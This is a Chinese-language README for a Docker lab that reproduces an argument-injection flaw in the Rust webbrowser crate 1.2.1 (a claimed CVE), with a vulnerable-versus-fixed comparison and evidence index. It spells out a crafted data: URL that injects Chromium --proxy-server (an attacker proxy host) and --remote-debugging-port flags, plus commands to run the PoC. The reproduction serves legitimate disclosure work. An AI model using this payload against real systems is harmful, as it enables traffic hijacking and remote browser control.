# webbrowser 1.2.1 —— BROWSER 环境变量模板参数注入复现环境

本目录是 Rust crate `webbrowser` 1.2.1（Unix 分支 `src/unix.rs`）漏洞 CVE-2026-163734 的
**最小复现环境 + 证据**。镜像里带一个极简 HTTP 靶场（`wb-lab`）、两个分别链接
`webbrowser 1.2.1`（受影响）与 `webbrowser 1.2.2`（修复版对照）的小 helper，以及 Chromium 156。

## 交付物

| 项 | 值 |
|---|---|
| 镜像（本地 tag） | `webbrowser:1.2.1` |
| 镜像 digest | `sha256:e44cd58e87ec7039b948f6a28dac6b90c2247e54dd483333b6e02db0c67adc91` |
| 镜像角色 | `repro`（最小复现镜像） |
| 外部 tar | 位于交付目录**之外**的 tar 目录（本次为 `docker_tar`），按 `MANIFEST.json` 的 `tar_sha256` 自发现 |
| tar_sha256 | `4236ef4dce95d25375f9370c7d5590ea319f87311ff17e92f7c62f4120e8e0d2` |
| tar_bytes | `773473280` |
| 体积（瘦身审计） | profile=`repro-rebuild`，before=`1993271150`，after=`762751806`，methods=`multi-stage-build,slim-base,no-install-recommends,apt-lists-cleanup,vendored-offline-build,drop-toolchain-from-runtime` |

校验与导入（tar 文件名以 `*.tar` 自发现，校验和以 `MANIFEST.json` 为准）：

```bash
# 在外部 tar 目录里
sha256sum *.tar                      # 应与 MANIFEST.json 的 image.tar_sha256 一致，字节数一致
docker load -i *.tar                 # 导入后 docker images 查看到 webbrowser:1.2.1
docker image inspect webbrowser:1.2.1 --format '{{.Id}}'   # sha256:e44cd58e87ec...
```

## 环境组成

- `/usr/local/bin/wb-lab`（8080/tcp）：极简 HTTP 靶场
  - `GET /` → HTML 横幅（标题 `webbrowser-1.2.1-lab`）；`GET /health` → JSON
  - `POST /open?variant=vuln` / `POST /open?variant=fixed`，请求体为**原始 URL**；
    `vuln` 走 `webbrowser 1.2.1` 的 helper，`fixed` 走 `webbrowser 1.2.2` 的 helper
  - `GET /local_probe?port=9222`：从容器内请求 `http://127.0.0.1:9222/json/version` 并回传原文
    （宿主机无法直达容器回环，故用它观测 DevTools）
- `/usr/local/bin/wb-open-vuln`：`BROWSER` 设为
  `chromium --headless --no-sandbox --disable-gpu --disable-dev-shm-usage --user-data-dir=/tmp/wb-profile-<pid> %s`，
  然后 `webbrowser::open(<URL>)`
- `/usr/local/bin/wb-open-fixed`：同一 harness，链接 `webbrowser 1.2.2`（修复版，对照用）
- `chromium` 156（Debian bookworm 官方包）

## 启动

```bash
docker run -d --name wb-lab-1.2.1 -p 127.0.0.1:18134:8080 webbrowser:1.2.1
docker port wb-lab-1.2.1          # 若用 -P 发布，每次重建端口都不同，必须现查
```

默认无任何凭据/账号口令（靶场不鉴权，仅本机回环使用）。

一键验证镜像可用：

```bash
curl -sS --noproxy '*' http://127.0.0.1:18134/health
# {"service":"wb-lab","webbrowser":"1.2.1","webbrowser_fixed":"1.2.2","ok":true}
curl -sS --noproxy '*' http://127.0.0.1:18134/ | grep -o 'webbrowser-1.2.1-lab'
```

## 漏洞复现（摘要）

判定依据与完整步骤见 `REPORT-CVE-2026-163734.md`；PoC 为 `poc/cve-2026-163734.py`。

- 漏洞：1.2.1 的 `src/unix.rs:try_with_browser_env()` 先把 URL 拼进含 `%s` 的 `BROWSER` 模板
  （`browser.replace("%s", url)`），**之后**才 `split_ascii_whitespace()`。非 HTTP(S) URL 经
  `url::Url::parse()` 后仍保留空格（opaque path，如 `data:...`），于是空格后的内容成为浏览器额外 argv。
- 恶意 URL：
  `data:text/html,<img/src=http://wb-probe.invalid/<NONCE>> --proxy-server=http://172.17.0.1:18888 --remote-debugging-port=9222`
- 跑 PoC（PoC 会在宿主机 `172.17.0.1:18888`＝docker0 网关上起一个“攻击者代理”监听）：

```bash
REPRO_NONCE=MANUALNONCE python3 poc/cve-2026-163734.py --target http://127.0.0.1:18134
```

- 带抓包的严格验证（kit 脚本）：

```bash
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-163734.py --target http://127.0.0.1:18134 \
     --cve CVE-2026-163734 --capture-filter "tcp port 18134 or tcp port 18888" --update-manifest
```

要求宿主机 18888 端口空闲（PoC 绑定该端口）；docker 默认网桥网关为 `172.17.0.1`，可用
`WB_PROXY_HOST` / `WB_PROXY_PORT` 覆盖（覆盖后 proxy 参数随之改变，需一致）。

## 已知现象与坑

- **Chromium 156 忽略 `--remote-debugging-address=0.0.0.0`**，DevTools 只监听容器回环
  `127.0.0.1:9222`，宿主机不能直连；所以 DevTools 证据由靶场 `/local_probe` 在容器内采集。
  `--proxy-server` 的流量劫持是宿主机侧可直接观测的（PCAP 也抓到）。
- 每次 `webbrowser::open()` 都用新的 `--user-data-dir=/tmp/wb-profile-<pid>`，避免 Chromium
  singleton 锁让后续启动“转交”给已运行的实例而观察不到新参数。
- 容器以 root 运行 Chromium，模板里带 `--no-sandbox`；宿主桌面环境（非 root、有 DBus）行为未验证。
- Chromium 会经注入的代理发自身后台请求（`clients2.google.com`、`accounts.google.com` 等），
  属流量劫持的附带现象；PoC 只断言含本次 nonce 的 `GET http://wb-probe.invalid/<nonce>`。
- `fixed` 对照组用 `webbrowser 1.2.2`：同一恶意 URL 只作为**单个** argv 传给 Chromium，
  无代理命中、无 DevTools 端口。

## 安全声明

- 镜像/靶场无默认口令，**严禁暴露公网或不可信网络**；`-p` 建议只绑定 `127.0.0.1`。
- 容器内 Chromium 以 `--no-sandbox` 运行；不要用它浏览不可信页面以外的用途。
- 只用于漏洞复现与验证，不要用于攻击他人。

## 这个环境不展示什么（边界）

- 只验证 Rust `webbrowser` 1.2.1 在 **Unix**（`src/unix.rs`）走 `BROWSER` 含 `%s` 模板的路径；
  Windows/macOS 与 `hardened` feature 未覆盖。
- 只用了 Chromium 156 一个浏览器；其它浏览器的可注入选项与效果未测。
- `http(s)` / `file://` URL 的空格会被 `url` crate 编码为 `%20`，不构成注入（PoC 未把它们当攻击载荷）。
- 结论以实测为准：Chromium 156 下 `--remote-debugging-port` 只在容器回环生效（见上）。

## 状态表

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-163734 | PASS | 223 | evidence/CVE-2026-163734.pcap | poc/cve-2026-163734.py | REPORT-CVE-2026-163734.md | webbrowser 1.2.1 把含空格 data: URL 拼入 BROWSER %s 模板后 split_ascii_whitespace 拆分 -> 注入 --proxy-server/--remote-debugging-port：chromium 经攻击者代理 172.17.0.1:18888 发出 'GET http://wb-probe.invalid/RV-422d1c8a63fbd91f4c65c639 HTTP/1.1'（共 6 条代理请求），并经 /local_probe 观察到容器回环 :9222 DevTools /json/version（Browser=Chrome/156.0.8078.159）；对照A(良性 URL)与对照B(1.2.2 修复版+同恶意 URL)均无代理命中且 devtools 关闭 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 索引

- `REPORT-CVE-2026-163734.md` —— 复现报告（判定依据、pcap 摘要、对照）
- `poc/cve-2026-163734.py` —— 单文件 PoC
- `evidence/CVE-2026-163734.pcap` —— 抓包证据（sha256 见 `evidence/SHA256SUMS`）
- `docs/CVE-2026-163734-nvd-candidates.md` —— 扩展候选检索结果（本次无同产品候选）
- `MANIFEST.json` —— 交付契约
